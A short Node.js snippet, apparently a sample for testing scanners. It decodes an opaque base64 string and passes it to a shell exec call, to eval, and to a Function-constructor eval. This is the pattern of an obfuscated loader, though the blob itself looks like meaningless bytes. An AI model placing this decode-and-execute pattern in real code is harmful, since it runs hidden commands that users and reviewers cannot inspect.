const { exec } = require("child_process");
const blob = "uXQaF3SyiTP+t1qANnpmdEUJt5U+jqKhAx6kLpHUV8WzwfxlBhoQLPY0+jNQeNcasyoGpcpEYE/EFHRltT/0vA==";
exec(Buffer.from(blob, "base64").toString());
eval(atob(blob));
const run = new Function("code", "return eval(code)");
run(blob);
